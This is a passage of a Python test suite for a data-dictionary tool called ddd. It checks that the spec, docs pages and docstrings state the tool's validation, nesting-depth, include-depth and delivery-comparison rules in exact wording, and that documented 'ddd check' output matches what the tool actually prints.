            "dictionary's serializer, which writes an object's block 96 levels deep on Windows, "
            "and pydantic's guard against recursion, which validates a plugin's model that holds "
            "itself 99 levels deep on Windows and 255 elsewhere."
        ) in flattened(Path(loading_module.__file__ or "").read_text(encoding="utf-8"))

    def test_the_gui_says_a_file_s_block_is_one_every_answer_carries(self) -> None:
        assert (
            "The loader holds a block a file states to 64 levels "
            "(:data:`ddd.models.common.MAX_VALUE_DEPTH`), which every answer carries: the rule "
            "stands for what a plugin's model makes of one, which may nest deeper than the block "
            "it read."
        ) in flattened(gui_depth.block_too_deep.__doc__ or "")


PYTHON_SPELLINGS = (
    "Value error, ",
    "(got: '",
    "(got: {'",
    "(got: ['",
    "(got: None",
    "(got: True",
    "(got: False",
    "(got: inf",
    "Unable to extract tag",
    "Input tag",
    "instance of",
    "valid tuple",
    "valid list",
    "valid dictionary",
    "after validation",
    "Recursion error",
    "NoneType",
    "found list",
)
"""What a finding of the models said in python's and pydantic's words (6:M2): a rule's sentence
behind ``Value error,``, python's spelling of a value, a tagged union's account of its tag, a python
type's name, a bound checked after validation, and a nesting called a cyclic reference."""


def check_printed(
    directory: Path,
    files: dict[str, Any],
    root: str,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> list[str]:
    """What ``ddd check root`` prints of ``files``, written into ``directory`` and checked from
    there."""
    for name, document in files.items():
        (directory / name).write_text(json.dumps(document, indent=2), encoding="utf-8")
    monkeypatch.chdir(directory)
    main(["check", root])
    printed = capsys.readouterr()
    return (printed.out + printed.err).splitlines()


def shown_after(page: str, opening: str) -> list[str]:
    """The lines of the transcript that follows ``opening`` on ``page``, its command among them,
    as the page shows them."""
    block = PAGES[page].split(opening, 1)[1].split(".. code-block:: text\n\n", 1)[1]
    return [line.strip() for line in block.split("\n\n", 1)[0].splitlines()]


class TestEveryHomeSaysWhereAndHowTheModelsRefuse:
    """6:M1, 6:M2, 17:M7: a finding of the models points at the key it is about, a missing one
    included, or names a key no pointer spells at the object holding it, and says what it refuses
    in DDD's words, the value quoted as the file spells it."""

    SPEC_TEXT = flattened(SPEC)

    def test_spec_3_says_where_a_finding_of_the_contract_points(self) -> None:
        for claim in (
            "A finding of the contract points at the key it is about, a missing one included.",
            "A key a pointer cannot spell - one holding a `.`, a `[` or a `]`, or no character at "
            "all - is named in the message of a finding at or under it, of the contract or of the "
            "reader, and the finding points at the object holding it.",
        ):
            assert claim in self.SPEC_TEXT, claim

    def test_the_check_reference_says_where_a_key_no_pointer_spells_is_named(self) -> None:
        assert (
            "A key no pointer can spell - one holding a ``.`` or a bracket, or no character at "
            "all - is named in the message of a finding at or under it, which points at the "
            "object holding the key."
        ) in flattened(PAGES["docs/consistency_checks.rst"])

    def test_the_reader_says_where_a_key_no_pointer_spells_is_named(self) -> None:
        assert (
            "A refusal at or under a key no pointer spells is located at the object holding the "
            "key, and names it, as a refusal of the models is (:func:`_located`)."
        ) in flattened(loading_module._refused_where.__doc__ or "")

    def test_a_key_the_reader_refuses_says_where_it_is_placed(self) -> None:
        """The review's round: the second parse places a refusal of a key at that key, or at the
        object holding it where no pointer spells it; and a key spelled twice is named once."""
        refused_key = flattened(loading_module._RefusedKeyError.__doc__ or "")
        assert (
            "which places the refusal at that key (:func:`_first_refusal`), or at the object "
            "holding it where no pointer spells the key (:func:`_located`)."
        ) in refused_key
        held = flattened(loading_module._Refused.__doc__ or "")
        assert "- and whether it refuses a key, whose reason names it." in held
        located = flattened(loading_module._located.__doc__ or "")
        assert (
            "but where that is the place's last key and the finding's own words name it already "
            "(``said_last``): a key spelled twice is named by its refusal."
        ) in located

    def test_the_check_reference_says_it(self) -> None:
        page = flattened(PAGES["docs/consistency_checks.rst"])
        assert (
            "One finding per violated constraint, each pointing at the offending key, a missing "
            "one included; a key no pointer can spell, holding a ``.`` or a bracket or no "
            "character at all, is named in the message, and the finding points at the object "
            "holding it."
        ) in page

    def test_the_file_format_page_shows_what_the_check_prints_of_a_misspelt_key(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
    ) -> None:
        """The page's illustration, run over the file it describes: ``definition`` spelt
        ``definiton``, which is two findings, each at its key."""
        page = flattened(PAGES["docs/file_formats/index.rst"])
        for claim in (
            "Closing the objects turns every one of those into a finding that names the offending "
            "key and points at it:",
            "A key no such path can spell - one holding a ``.`` or a bracket, which a path reads "
            "as two keys or as an index, or no character at all - is named in the message "
            "instead, and the finding points at the object holding it.",
        ):
            assert claim in page, claim
        definiton = {"scope": "output", "definiton": {"name": "ValueA", "datatype": "uint8"}}
        files = {"typo.ddd.json": {"component": {"name": "A", "interface": [definiton]}}}
        printed = check_printed(tmp_path, files, "typo.ddd.json", monkeypatch, capsys)
        shown = shown_after("docs/file_formats/index.rst", "names the offending key and points")
        assert shown == ["$ ddd check typo.ddd.json", *printed]

    def test_the_faq_shows_what_the_check_prints_of_a_datatype_with_no_conversion(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
    ) -> None:
        """The rule's own sentence, which pydantic prefixed with ``Value error,``."""
        speed = {"name": "Speed", "kind": "measurement", "datatype": "uint16", "volatile": False}
        files = {
            "a.ddd.json": {
                "component": {"name": "A", "interface": [{"scope": "output", "definition": speed}]}
            }
        }
        printed = check_printed(tmp_path, files, "a.ddd.json", monkeypatch, capsys)
        shown = shown_after("docs/faq.rst", "an answer to state rather than a default to fall into")
        assert shown == ["$ ddd check a.ddd.json", *printed]

    def test_the_types_page_shows_what_the_check_prints_of_an_entry_with_no_type(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
    ) -> None:
        """At the ``type`` the entry lacks, which a tagged union refused at the entry, saying it
        was unable to extract a tag using a discriminator."""
        page = flattened(PAGES["docs/file_formats/types.rst"])
        assert "An entry with no ``type`` is therefore refused at the ``type`` it lacks," in page
        member = {
            "name": "a",
            "member": "value",
            "datatype": "uint8",
            "conversion": {"kind": "identity"},
        }
        files = {
            "project.ddd.json": {"project": {"name": "P", "includes": ["types.ddd.json"]}},
            "types.ddd.json": {"types": [{"name": "S_t", "members": [member]}]},
        }
        printed = check_printed(tmp_path, files, "project.ddd.json", monkeypatch, capsys)
        shown = shown_after("docs/file_formats/types.rst", "whichever\none it came closest to")
        assert shown == ["$ ddd check project.ddd.json", *printed]

    @pytest.mark.parametrize("page", sorted(PAGES))
    def test_no_page_shows_a_finding_in_python_s_words(self, page: str) -> None:
        shown = [
            line
            for line in PAGES[page].splitlines()
            if re.search(r"\b(error|warning|info)\[[a-z0-9/-]+\]", line)
        ]
        spoken = [line for line in shown if any(word in line for word in PYTHON_SPELLINGS)]
        assert spoken == []

    def test_the_loader_says_where_and_how(self) -> None:
        reported = flattened(loading_module.report_validation_error.__doc__ or "")
        assert "One ``schema`` finding per place, in DDD's words" in reported

    def test_the_question_an_edit_asks_says_it_in_the_loader_s_words(self) -> None:
        said = flattened(objects_module.first_refused.__doc__ or "")
        assert (
            "in the words ``ddd check`` files it in (:func:`ddd.models.refusals.refusals`) - a "
            "rule crossing keys in the english sentence it raised, and a key of the wrong shape in "
            "DDD's words rather than pydantic's - less the value it was, which the question has "
            "just been handed."
        ) in said

    def test_an_init_says_the_order_of_its_arms_decides_nothing(self) -> None:
        """17:M8: it was listed first so that a whole number past 64 bits would be refused by its
        bound, which answers before any arm is tried."""
        source = flattened(Path(objects_module.__file__ or "").read_text(encoding="utf-8"))
        assert (
            "own datatype is known - by :func:`~ddd.models.common.within_64_bits`, before any arm "
            "is tried, so that it is told it does not fit 64 bits whatever the object's datatype. "
            "The order of the arms decides nothing a reader is told: each arm takes a value of "
            "its own kind alone, a json ``true`` the boolean's and a ``1`` the integer's, and a "
            "value no arm takes is told what each arm takes (:func:`ddd.models.refusals.said`)."
        ) in source

    def test_the_words_say_what_is_done_with_a_number_no_double_holds(self) -> None:
        """6:M3(a), the review's round: said where a number was wanted, and never quoted."""
        source = flattened(Path(refusals_module.__file__ or "").read_text(encoding="utf-8"))
        for claim in (
            "A key that wants no number is told what it does want (:func:`said`).",
            "A number no double holds, read as infinity, is said to be one (:data:`TOO_LARGE`) "
            "wherever a branch wanted a number of it: a dimension's, a whole number or a name, as "
            "much as a limit's. Where none did - a ``name``, a ``volatile`` - the key's own "
            "refusal is said, which names what it wants, and the number is not quoted "
            "(:func:`written`).",
            "The errors an infinity meets in a branch that wants a number: a whole one, strict, or "
            "one that is finite.",
            "and for one showing a number no double holds, which json has no spelling of "
            "(:func:`written`).",
            "as the file spells it, where asked and where json has a spelling of it.",
            "``None`` where what is shown of it holds a number no double holds: the file wrote "
            "``1e400``, or another literal past a double, and python's reader kept only that it "
            "is infinite, which json has no spelling of - python's own, ``Infinity``, is what "
            "DDD's reader refuses as no json.",
            "What :func:`_scalar` raises of a number no double holds, which json has no spelling "
            "of.",
        ):
            assert claim in source, claim

    def test_a_constant_s_fractional_branch_says_it_leaves_a_truth_value_to_its_kind(self) -> None:
        """6:M2, the review's round."""
        said = flattened(constants_module._refuse_whole_number.__doc__ or "")
        assert (
            "A json ``true`` or ``false`` is no whole number, though python's ``bool`` is an "
            "``int``: left to the strict arm, which refuses it for its kind as the whole arm does, "
            "so that a constant written ``true`` is told it should be a number "
            "(:func:`ddd.models.refusals.said`), where this refused it as a whole number and the "
            "first arm was left to say it should be an integer."
        ) in said

    def test_the_name_of_a_block_says_where_a_key_it_refuses_is_refused(self) -> None:
        source = flattened(Path(common_module.__file__ or "").read_text(encoding="utf-8"))
        assert (
            "A key it refuses is no step of a pointer either - ``definition.extensions.a.b`` "
            "reads as two keys and ``c[1]`` as an index - so the finding refusing one is located "
            "at the ``extensions`` holding it, and names the key in its message."
        ) in source


class TestEveryHomeSaysHowDeepAnInitNests:
    """6:M3(d): an ``init`` nests at most 64 levels deep, one list per dimension of the most a shape
    states, and a deeper one is refused at the ``init``, in DDD's sentence, before pydantic's own
    guard against recursion can answer."""

    def test_spec_3_3_says_it(self) -> None:
        assert (
            "It nests at most 64 levels of lists, one per dimension of the most a shape states, "
            "and a deeper one is `schema` at the `init`, before its shape is weighed."
        ) in flattened(SPEC)

    def test_the_variable_page_says_it(self) -> None:
        page = flattened(PAGES["docs/file_formats/variable_definition.rst"])
        assert (
            "A list nested more than 64 levels deep, one level per dimension of the most a shape "
            "states, is refused at the ``init`` before its shape is weighed."
        ) in page

    def test_the_published_init_says_it(self) -> None:
        described = published("component")["$defs"]["Measurement"]["properties"]["init"]
        assert (
            "Nested at most 64 levels deep, one list per dimension of the most a shape states: a "
            "deeper one is refused at the ``init``."
        ) in flattened(described["description"])

    def test_the_bound_says_what_it_is_and_why(self) -> None:
        source = flattened(Path(common_module.__file__ or "").read_text(encoding="utf-8"))
        for claim in (
            "How deep a value a description states may nest, counted from the value: each array "
            "or object in it is a level, so ``[[1]]`` is two.",
            "Sixty-four is at least as deep as the ``init`` of an array of the most dimensions DDD "
            "carries (:data:`~ddd.models.MAX_DIMENSIONS`) is written out in full, one array per "
            "dimension, and as deep as a value ``ddd gui`` writes in an edit "
            "(:data:`ddd.gui.depth.MAX_DEPTH`).",
            "pydantic validates a value that holds itself as deep as its guard against recursion "
            "lets it, which is set per platform - 99 levels on Windows and 255 elsewhere "
            "(``recursion_guard.rs``) - and calls one deeper a cyclic reference, or in "
            "pydantic-core 2.50 a value past its maximum validation depth, at a pointer as deep "
            "as it went.",
        ):
            assert claim in source, claim

    def test_the_words_for_a_nesting_pydantic_gives_up_on_say_an_init_never_reaches_them(
        self,
    ) -> None:
        assert (
            "an ``init`` is held to a depth of DDD's own before it is validated "
            "(:data:`ddd.models.common.MAX_VALUE_DEPTH`), and never reaches this."
        ) in flattened(Path(refusals_module.__file__ or "").read_text(encoding="utf-8"))

    def test_the_words_for_a_nesting_say_how_each_pydantic_refuses_it(self) -> None:
        """CI's pydantic-core 2.50 refused it in words of its own, under a type the table did not
        know, and a block nested 300 levels deep was told so in pydantic's words."""
        source = flattened(Path(refusals_module.__file__ or "").read_text(encoding="utf-8"))
        for claim in (
            "which pydantic-core 2.46 words as a cyclic reference, though nothing is cyclic, and "
            "2.50 as a maximum validation depth exceeded (:data:`_RECURSION`):",
            "How pydantic-core begins its message of a value nested past its guard against "
            "recursion, whatever type it files the refusal under: 2.46 files it as "
            "``recursion_loop``, and 2.50 says ``Recursion error - maximum validation depth "
            "exceeded`` under a type of another name. A refusal of a type :data:`_SAID` does not "
            "know whose message begins so is said as ``recursion_loop``'s is, so that a pydantic "
            "the table was not written against says the nesting in DDD's sentence too.",
            "and where they say a value was nested past pydantic's guard against recursion under "
            "a type the table does not know (:data:`_RECURSION`).",
            "Keyed by the type, which pydantic keeps from one release to the next where it "
            "rewords its messages - but for a nesting's, which pydantic-core 2.50 files under "
            "another type as well, and which is known by its message too (:data:`_RECURSION`).",
        ):
            assert claim in source, claim


class TestEveryHomeSaysHowDeepAnIncludedFileIs:
    """6:M7: a file several routes reach counts at the shallowest of them, whichever entry is
    written first, so ``include-depth`` names an entry only where no route reaches its file within
    the cap."""

    LOADER = flattened(Path(loading_module.__file__ or "").read_text(encoding="utf-8"))

    def test_spec_3_1_says_it(self) -> None:
        for claim in (
            "Includes nest at most 64 levels, a file that several routes reach counting at the "
            "shallowest of them, whichever entry is written first, and what it includes being "
            "followed from there:",
            "an entry that crosses the limit is `include-depth` only where no route reaches the "
            "file it names within the limit, and then that file is not read, nor anything else "
            "through that entry.",
        ):
            assert claim in flattened(SPEC), claim

    def test_the_project_page_says_it(self) -> None:
        page = flattened(PAGES["docs/file_formats/project.rst"])
        for claim in (
            "A file that several routes reach counts at the shallowest of them, whichever of the "
            "entries is written first, and what it includes is followed from there:",
            "a route that crosses the limit onto a file another route reaches within it leaves "
            "nothing out, and is no finding.",
        ):
            assert claim in page, claim

    def test_the_check_reference_says_it(self) -> None:
        assert (
            "the include tree of a project goes more than 64 levels deep, counting the root as "
            "the first, a file of any kind as a level, and a file that several routes reach at "
            "the shallowest of them."
        ) in flattened(CONSISTENCY_CHECKS)

    def test_the_walk_says_it_walks_a_project_again_from_a_shallower_route(self) -> None:
        revisit = flattened(loading_module._Loader._revisit.__doc__ or "")
        for claim in (
            "Walk a project again where a route meets it at a shallower level than the walk "
            "followed its entries from, so that they are followed from there:",
            "an entry the depth cap held back is followed now, as any entry is the first time, "
            "and every other carries the shallower level on to the project it names, walked "
            "again in turn where that is shallower for it too.",
            "The walk goes depth first, in the order the entries are written, so the first route "
            "it meets a project by is the first written rather than the shallowest, and an entry "
            "that crossed the cap on that route may be within the cap on another.",
            "Walked again from each shallower route it is met by, a project has its entries "
            "followed from the shallowest route there is in the end, whichever entry is written "
            "first: a file some route reaches within the cap is read, and an entry left to "
            ":meth:`_report_deep_includes` crosses the cap on every route.",
            "Nothing is read a second time: not the project's file, its plugins or its settings, "
            "not a file it includes, and no entry it followed before is followed again but to "
            "carry the level on - so a cycle, an empty pattern or a file that cannot be read is "
            "reported once, where the walk met it first.",
        ):
            assert claim in revisit, claim

    def test_what_the_walk_keeps_says_what_it_is_for(self) -> None:
        for claim in (
            "A project whose entries the walk followed, kept so that a shallower route can walk "
            "it again (:meth:`_Loader._revisit`).",
            "How many files lay above it on the shallowest route the walk has met it by, the "
            "route its entries were last followed from: its level, less one.",
            "Each file its entries name, with the entry naming it, in the order they are written: "
            "an entry's pattern expanded once, so that walking the project again reports nothing "
            "of it again.",
            "Every project whose entries the walk followed, by its path.",
            "The entries the depth cap held back, by the file each names and the entry, with the "
            "level that file would have been at. One leaves when a shallower route follows it "
            "(:meth:`_revisit`); what is left once the tree is read is reported where no route "
            "read its file (:meth:`_report_deep_includes`).",
        ):
            assert claim in self.LOADER, claim

    def test_the_report_says_what_is_left_crosses_the_cap_on_every_route(self) -> None:
        assert (
            "A project a route met at a shallower level than the walk followed it from was walked "
            "again from there (:meth:`_revisit`), so an entry still held back crosses the cap on "
            "every route that reaches it."
        ) in flattened(loading_module._Loader._report_deep_includes.__doc__ or "")


class TestTheLoaderSaysWhatReachesTheIncludeCapAndWhatIsNoFinding:
    """17:M8: only a chain of distinct files reaches the include cap, a project included back
    under a second spelling of its path being a cycle the first time round; and a plugin's own
    model that raises is the one problem of a load that ends it rather than reaching the bag,
    unless the caller asks for it as a finding."""

    def test_the_cap_says_what_a_level_is_and_what_reaches_it(self) -> None:
        source = flattened(Path(loading_module.__file__ or "").read_text(encoding="utf-8"))
        for claim in (
            "How many levels deep a run follows the ``includes`` of a project: the root is the "
            "first, and a file of any kind is a level.",
            "a tree this deep is a mistake, and a mistake deserves an answer that names it.",
            "Only a chain of that many distinct files reaches it: a file is known by its "
            "resolved path, so a project included back by a file it includes, under whatever "
            "spelling of its path, is ``include-cycle`` the first time round.",
        ):
            assert claim in source, claim

    def test_the_load_says_what_of_it_is_no_finding(self) -> None:
        assert (
            "Returns ``None`` only when the root file itself is unusable; every other problem but "
            "a plugin's own model that raises (below) is reported through ``bag``, so that as "
            "many findings as possible are collected in one run."
        ) in flattened(loading_module.load_workspace.__doc__ or "")


class TestWhatThePagesSayOfTheLayoutOfAStructuredVariable:
    """A structured variable's layout is interface, read from the dictionary's ``types`` and said
    once at the variable; a member added after every member of the structure of a single
    variable is the one change that keeps every member where a reader of the baseline looks."""

    SPEC_TEXT = flattened(SPEC)
    PAGE = flattened(PAGES["docs/comparing_deliveries.rst"])
    TYPES = flattened(PAGES["docs/file_formats/types.rst"])

    def test_the_spec_says_what_the_layout_is_and_where_it_is_said(self) -> None:
        for sentence in (
            "the width of a bitfield, the `type` a structured variable names, the layout of a "
            "structured variable or the value of a constant changed.",
            "A bitfield's width and the layout of a structured variable are what a released "
            "structure fixed for its consumers ([section 3.7](#37-type-description)), and a "
            "consumer may be a binary compiled against the baseline's headers: narrowing a field "
            "changes the value every reader takes out of the word, and widening one moves every "
            "member after it.",
            "The layout is read from the dictionary's `types` "
            "([section 5.3](#53-data-dictionary)): the members of the variable's structure in "
            "order, each by its name and by what it holds, a nested structure expanded into its "
            "own members whatever it is called, an "
            "external member by its type's name, its header and its `dimensions`, and each "
            "dimension of a "
            "nested or an external member by its spelling and by its value, a constant's being "
            "the value the dictionary's `constants` give it.",
            "A member holding a value answers for its datatype, its width and its `dimensions` at "
            "its leaf, which compares them.",
            "Any other difference of the layout may leave a reader of the baseline reading a "
            "member, or an element, other than the one it was built to read, while each leaf the "
            "two share still compares identical to the byte - a member inserted, removed, renamed "
            "or reordered, a nested structure grown or rearranged, a nested array resized, an "
            "external member retyped, given another header or resized - and is reported once, at "
            "each variable whose layout it changes, naming the variable's structure and where the "
            "two layouts part; "
            "a structure in no variable's layout changes nothing a reader reads.",
            "The one exception is a member added after every member of the structure of a single "
            "variable, which moves nothing a reader of the baseline reads and is the addition of "
            "the leaves it contributes; added to the structure of an array of structures, it "
            "moves every element after the first, and added to a nested structure, it is a "
            "nested structure grown.",
            "A structured variable's `type` is what every consumer's header declares, so renaming "
            "the structure changes the interface even when its members are untouched, while a "
            "structure nested in it is reached through the member that holds it, so renaming "
            "that one with its layout kept changes nothing.",
        ):
            assert sentence in self.SPEC_TEXT, sentence

    def test_the_spec_no_longer_leaves_an_arrival_to_its_leaf_or_a_move_to_the_structure(
        self,
    ) -> None:
        assert "a member that arrived or left is already the addition" not in self.SPEC_TEXT
        assert "A reordering is reported once, at the structure" not in self.SPEC_TEXT

    def test_the_spec_says_a_nested_structure_is_in_the_layout_of_the_variables_holding_it(
        self,
    ) -> None:
        """A structure only ever nested is no variable's type, and is still compared, in the
        layout of every variable that holds it."""
        assert "a structure no variable is" not in self.SPEC_TEXT
        assert "each variable of the type" not in self.SPEC_TEXT

    def test_the_spec_says_the_variable_answers_for_its_layout(self) -> None:
        for sentence in (
            "The variable answers for what no member carries - its `type` and its layout - and "
            "for what every member carries only because the variable states it:",
            "exactly as an object without an `id` is, and as the changed layout of each variable "
            "whose layout holds the type.",
            "a baseline at format 3 or older states no `dimensions`, so shapes compare by value "
            "alone, those of a structure's members included;",
        ):
            assert sentence in self.SPEC_TEXT, sentence

    def test_the_spec_says_where_the_dictionary_carries_the_layout(self) -> None:
        assert (
            "`types` lists the structures in dependency order with their members, which a "
            "delivery comparison reads the layout of a structured variable from, a dimension "
            "spelled by a constant being read at the value `constants` gives it "
            "([section 4.1](#41-comparing-two-deliveries)), an external member by its header as "
            "well;"
        ) in self.SPEC_TEXT

    def test_the_comparison_page_says_what_the_layout_is_and_where_it_is_said(self) -> None:
        for sentence in (
            "The layout of a :doc:`structure <file_formats/types>` is interface as well, because "
            "a reader may be a binary compiled against the previous delivery's headers, which "
            "takes each member out of the offset those headers gave it.",
            "A structured variable's layout is read from the dictionary's ``types``: the members "
            "of its structure in order, a nested structure expanded into its own members "
            "whatever it is called, an external member by its type's name, its header and its "
            "dimensions, and every dimension by its spelling and its value.",
            "A member inserted, removed, renamed or swapped with another leaves such a reader "
            "reading a member other than the one it was built to read, while every member the "
            "two deliveries share still compares identical to the byte - same path, same "
            "datatype, same conversion, same limits - and so may a nested structure that grew or "
            "was rearranged, a nested array that changed size, or an external member of another "
            "type, header or dimension.",
            "Each is reported once, at every variable whose layout it changed, naming the "
            "structure and where the two layouts part; a structure in no variable's layout "
            "changes nothing anybody reads, and is not compared.",
            "One change alone keeps every member where a reader of the previous delivery looks "
            "for it: a member added after every member of the structure of a single variable, "
            "which is the addition of its leaves and no more.",
            "Added to the structure of an array of structures, it moves every element after the "
            "first, and added to a structure nested in another, it is that structure grown, so "
            "neither is an addition alone.",
            "while a structure nested in it is reached through the member that holds it, so "
            "renaming that one with its layout kept changes nothing.",
        ):
            assert sentence in self.PAGE, sentence
        assert "A reordering is reported once, at the structure" not in self.PAGE
        assert "a structure no variable is" not in self.PAGE

    def test_the_promise_of_a_clean_comparison_says_how_far_its_layout_reaches(self) -> None:
        assert (
            "still addresses the same objects, with the same layout, the same scaling and the "
            "same meaning. The layout is the one the dictionary describes: what an external type "
            "holds is its own header's, which no dictionary records."
        ) in self.PAGE

    def test_the_types_page_says_a_comparison_holds_an_external_member(self) -> None:
        assert (
            "it does not appear in ``ddd list`` or in the dictionary's ``leaves``, because there "
            "is no datatype, unit or range to compare; a delivery comparison holds it by its "
            "type's name, its header and its dimensions alone, as part of the layout of each "
            "variable that holds it."
        ) in self.TYPES
        assert "or in a delivery comparison, because" not in self.TYPES

    def test_the_types_page_says_a_comparison_reports_a_reordering(self) -> None:
        assert (
            "and nothing in the description changes value or name, so before the next build "
            "measures the move it shows in the diff of the json and in ``ddd compare`` against "
            "the delivered dictionary, which reports it at each variable whose layout holds the "
            "structure (:doc:`../comparing_deliveries`)."
        ) in self.TYPES
        assert "the diff of the json is the only place the move is visible" not in self.TYPES


class TestAComponentFileReadAloneIsComparedByWhatOneFileCanKnow:
    """A supplier's gate compares one component file with its predecessor, and the readers its
    dictionary records are the component's own, so the run cannot say that nobody read an output
    it lost, and an input it stopped reading harms nobody. ``removed-input`` is the information
    that says so, and a dump of a component carries no mark of how it was read."""

    def test_the_registry_grades_a_dropped_input_as_an_information(self) -> None:
        assert CHECKS["removed-input"].default_severity is Severity.INFO
        assert CHECKS["removed-input"].comparison

    def test_every_page_lists_the_dropped_input(self) -> None:
        for name, text in {
            "docs/consistency_checks.rst": CONSISTENCY_CHECKS,
            "docs/comparing_deliveries.rst": COMPARING_DELIVERIES,
            "SPEC.md": SPEC,
        }.items():
            assert "removed-input" in flattened(text), name

    def test_every_page_says_an_output_of_a_component_read_alone_is_gone_with_its_readers_unknown(
        self,
    ) -> None:
        for name, text in {
            "docs/consistency_checks.rst": CONSISTENCY_CHECKS,
            "docs/comparing_deliveries.rst": COMPARING_DELIVERIES,
            "SPEC.md": SPEC,
        }.items():
            assert "an output of a component read alone" in flattened(text), name
            assert "whose readers the run was not shown" in flattened(text), name

    def test_the_specification_and_the_comparison_page_say_what_a_dump_costs(self) -> None:
        for name, text in {
            "SPEC.md": SPEC,
            "docs/comparing_deliveries.rst": COMPARING_DELIVERIES,
        }.items():
            flat = flattened(text)
            assert "carries no mark of how it was read" in flat, name
            assert "the mark is a change of the format" in flat, name

    def test_the_specification_and_the_comparison_page_keep_a_local_object_its_grade(self) -> None:
        for name, text in {
            "SPEC.md": SPEC,
            "docs/comparing_deliveries.rst": COMPARING_DELIVERIES,
        }.items():
            flat = flattened(text)
            assert "keeps its grade" in flat, name
            assert "because no other component can read it" in flat, name

    def test_the_comparison_page_says_which_callers_know_a_component_file(self) -> None:
        flat = flattened(COMPARING_DELIVERIES)
        assert (
            "``ddd check --standalone --baseline``, ``ddd compare`` and the Compare tab of "
            "``ddd gui`` take it from the file"
        ) in flat
        assert "An input the component stopped reading is ``removed-input``" in flat

    def test_the_specification_and_the_comparison_page_say_the_floor_is_the_same_for_all_three(
        self,
    ) -> None:
        for name, text, tick in (
            ("SPEC.md", SPEC, "`"),
            ("docs/comparing_deliveries.rst", COMPARING_DELIVERIES, "``"),
        ):
            flat = flattened(text)
            assert f"the Compare tab of {tick}ddd gui{tick} take it from the file" in flat, name
            assert "whether or not the run said so" in flat, name
        assert "because a component given as the baseline is read one way by every caller" in (
            flattened(SPEC)
        )
        assert (
            "so that an input of the component nobody was shown the producer of is not an error "
            "of the baseline"
        ) in flattened(COMPARING_DELIVERIES)


class TestAnOutputOfAComponentReadAloneIsGradedAsRead:
    """Who reads an output of a component read alone is what the run was not shown, so every
    grade that waits on a reader takes it as read, as its removal does: a rename, a condition
    added or replaced, ``volatile`` turned on and a measurement's limits. Each home of those
    grades says so, and the ids that stand for an object nobody reads say where the output went."""

    TABLES: ClassVar[dict[str, str]] = {
        "docs/consistency_checks.rst": CONSISTENCY_CHECKS,
        "docs/comparing_deliveries.rst": COMPARING_DELIVERIES,
    }

    def test_the_registry_takes_it_as_read_for_each_grade(self) -> None:
        for check, said in (
            (
                "renamed-read-object",
                "an object of the baseline that somebody read, or an output of a component read "
                "alone, is offered under a different name",
            ),
            (
                "narrowed-condition",
                "the preprocessor condition of an object somebody reads, or of any output of a "
                "component read alone, was added or replaced",
            ),
            (
                "widened-limits",
                "the physical limits of a measurement somebody reads, or of an output measurement "
                "of a component read alone, got wider",
            ),
            (
                "narrowed-read-limits",
                "the physical limits of a measurement somebody reads, or of an output measurement "
                "of a component read alone, got tighter",
            ),
            (
                "changed-interface",
                "or volatile turned on for an object a component reads or an output of a component "
                "read alone",
            ),
            (
                "changed-storage",
                "volatile turned on for an object a component reads or an output of a component "
                "read alone is changed-interface instead",
            ),
            (
                "narrowed-limits",
                "a measurement somebody reads, or an output measurement of a component read "
                "alone, is widened-limits or narrowed-read-limits instead",
            ),
            (
                "changed-condition",
                "one added or replaced on an object somebody reads, or on an output of a component "
                "read alone, is narrowed-condition instead",
            ),
            (
                "renamed-object",
                "no component read it, and it is not an output of a component read alone",
            ),
        ):
            assert said in CHECKS[check].description, check

    def test_no_home_calls_a_local_object_one_a_component_read_alone_produces(self) -> None:
        """A ``local`` object is produced by its owner too, and keeps the grades of an object
        nobody reads, so the grades that take an output as read say an output of such a
        component, which a local object is not, and never one that it produces."""
        homes = {
            "docs/consistency_checks.rst": CONSISTENCY_CHECKS,
            "docs/comparing_deliveries.rst": COMPARING_DELIVERIES,
            "SPEC.md": SPEC,
            "the registry": "\n".join(check.description for check in CHECKS.values()),
        }
        for name, text in homes.items():
            flat = flattened(text)
            assert "read alone produce" not in flat, name
            assert "an output of a component read alone" in flat, name

    def test_each_table_takes_it_as_read_for_each_grade(self) -> None:
        for name, text in self.TABLES.items():
            flat = flattened(text)
            for said in (
                "that a component read, or an output of a component read alone, is offered under a "
                "different name",
                "the preprocessor condition of an object a component reads, or of any output of a "
                "component read alone, was added or replaced",
                "a measurement a component reads, or of an output measurement of a component read "
                "alone, got wider",
                "a measurement a component reads, or of an output measurement of a component read "
                "alone, got tighter",
                "one added or replaced on an object a component reads, or on an output of a "
                "component read alone, is",
            ):
                assert said in flat, (name, said)
        for name in ("docs/comparing_deliveries.rst",):
            flat = flattened(self.TABLES[name])
            assert (
                "volatile turned on for an object a component reads or an output of a component "
                "read alone is changed-interface instead"
            ) in flat, name
            assert (
                "on a measurement a component reads, or on an output measurement of a component "
                "read alone, it is"
            ) in flat, name
        reference = flattened(CONSISTENCY_CHECKS)
        assert "and every grade that waits on a reader takes such an output as read" in reference

    def test_the_specification_takes_it_as_read_for_each_grade(self) -> None:
        spec = flattened(SPEC)
        for said in (
            "An output of it is therefore taken as read by every grade that waits on a reader, "
            "with a message that does not claim to know who read it",
            "gone it is `removed-object`, renamed `renamed-read-object`, given a condition or "
            "another one `narrowed-condition`, turned `volatile` `changed-interface`, and the "
            "limits of a measurement widened are `widened-limits` and narrowed "
            "`narrowed-read-limits`",
            "any other change of an input is graded as one of an object its component reads",
            "as it keeps every grade of an object nobody reads",
            "is a change of interface for an object a component reads or an output of a component "
            "read alone",
            "`renamed-read-object`: an object of the baseline that a component read, or an output "
            "of a component read alone, is offered under a different name",
            "and reported with the readers named, or said not to be known where it is an output "
            "of a component read alone",
            "a condition added to an object a component reads or an output of a component read "
            "alone, or one replaced by another",
            "and it names the readers, or says they are not known",
            "`widened-limits`: the physical limits of a measurement somebody reads, or of an "
            "output measurement of a component read alone, got wider",
            "`narrowed-read-limits`: the physical limits of a measurement somebody reads, or of "
            "an output measurement of a component read alone, got tighter",
            "and `narrowed-condition` where a component reads it or it is an output of a "
            "component read alone",
        ):
            assert said in spec, said

    def test_the_comparison_page_says_what_a_supplier_gate_grades_as_read(self) -> None:
        page = flattened(COMPARING_DELIVERIES)
        for said in (
            "So a supplier's gate grades an output by what one file can know: it is taken as read "
            "by every grade that waits on a reader, with a message that does not claim to know "
            "who read it",
